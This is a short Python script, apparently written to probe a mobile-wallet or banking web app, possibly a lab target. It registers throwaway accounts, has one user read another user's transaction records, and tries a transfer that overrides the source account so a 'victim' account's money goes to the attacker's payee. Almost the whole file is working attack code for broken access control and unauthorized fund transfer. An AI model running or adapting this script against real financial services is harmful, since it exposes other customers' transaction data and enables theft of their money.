import sys, json, random
from vbclient import VB
base = sys.argv[1]
def mk():
    vb = VB(base); vb.handshake()
    u = 'sayf%d' % random.randint(100000, 999999)
    mob = '01' + ''.join(random.choice('0123456789') for _ in range(9))
    vb.post('register', {'username': u, 'email': u+'@t.local', 'mobile': mob, 'password': 'Passw0rd123!'})
    vb.post('login', {'email': u+'@t.local', 'password': 'Passw0rd123!'})
    return vb, vb.get('profile')['profile']

# user A makes a topup -> ref
A, a = mk()
i = A.post('topup/initialize', {'account_no':a['account_no'],'account_id':a['account_id'],'mobile_no':a['mobile'],'amount':50,'operator':'NIMBUS'})
tid = i.get('transaction_id')
A.post('topup/execute', {'transaction_id':tid,'recharge_mobile_no':a['mobile']})
refA = tid
print('A ref', refA)
# also grab A's opening credit ref
txs = A.get('transactions').get('transactions', [])
refs_A = [t['transaction_ref'] for t in txs]
print('A refs', refs_A)

# user B tries to read A's refs
B, b = mk()
for r in refs_A:
    g = B.get('transactions/'+r)
    print('B reads', r, '->', json.dumps(g)[:200])

# transfer from_account override (if transfer enabled)
if A.st.get('features',{}).get('transfer'):
    V, v = mk()  # victim with money
    payee = A.get('payees')['payees'][0]['account_no']
    x = A.post('transfer', {'from_account_no': v['account_no'], 'source_account_no': v['account_no'], 'account_no': v['account_no'], 'to_account_no': payee, 'amount': 100, 'note':'x'})
    print('from-override transfer', json.dumps(x)[:250], 'A bal', A.get('profile')['profile']['balance'], 'V bal', V.get('profile')['profile']['balance'])
